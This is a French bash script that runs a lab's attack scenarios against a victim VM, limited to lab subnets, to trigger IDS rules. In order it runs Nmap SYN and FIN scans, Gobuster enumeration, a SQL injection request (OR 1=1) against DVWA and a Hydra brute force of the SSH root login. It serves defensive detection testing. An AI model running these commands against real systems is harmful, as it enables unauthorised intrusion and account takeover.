#!/usr/bin/env bash
# =============================================================================
#  Enchaîne les scénarios d'attaque du laboratoire depuis Kali.
#  Usage : sudo ./run_scenarios.sh [IP_VICTIME] [LISTE_MOTS_DE_PASSE]
#  Cible exclusivement une VM du laboratoire.
# =============================================================================
set -uo pipefail

VICTIME="${1:-192.168.56.30}"
PASSLIST="${2:-passwords.txt}"
WORDLIST="/usr/share/wordlists/dirb/common.txt"
LOG="scenarios_$(date +%Y%m%d_%H%M%S).log"

case "$VICTIME" in
  192.168.56.*|10.10.20.*) ;;
  *) echo "Refus : $VICTIME n'est pas une adresse du laboratoire." >&2; exit 1 ;;
esac

etape() { printf '\n[%s] === %s ===\n' "$(date +%T)" "$1" | tee -a "$LOG"; }

etape "1. Ping (SID 1000001)"
ping -c 4 "$VICTIME" | tee -a "$LOG"

etape "2. Scan SYN Nmap (SID 1000002)"
nmap -sS -p 1-1000 "$VICTIME" | tee -a "$LOG"

etape "3. Scan FIN Nmap (SID 1000005)"
nmap -sF -p 1-200 "$VICTIME" | tee -a "$LOG"

etape "4. Énumération web Gobuster (SID 1000004)"
gobuster dir -q -u "http://$VICTIME" -w "$WORDLIST" | tee -a "$LOG"

etape "5. Injection SQL DVWA (SID 1000301)"
curl -s -o /dev/null -w "HTTP %{http_code}\n" \
  "http://$VICTIME:8081/?id=1'%20OR%201=1--" | tee -a "$LOG"

etape "6. Brute force SSH Hydra (SID 1000003)"
if [[ -f "$PASSLIST" ]]; then
  hydra -l root -P "$PASSLIST" -t 4 -f "ssh://$VICTIME" | tee -a "$LOG"
else
  echo "Liste $PASSLIST absente, étape ignorée." | tee -a "$LOG"
fi

etape "Terminé — vérifier fast.log sur l'IDS et Discover (event_type : \"alert\")"
echo "Journal : $LOG"
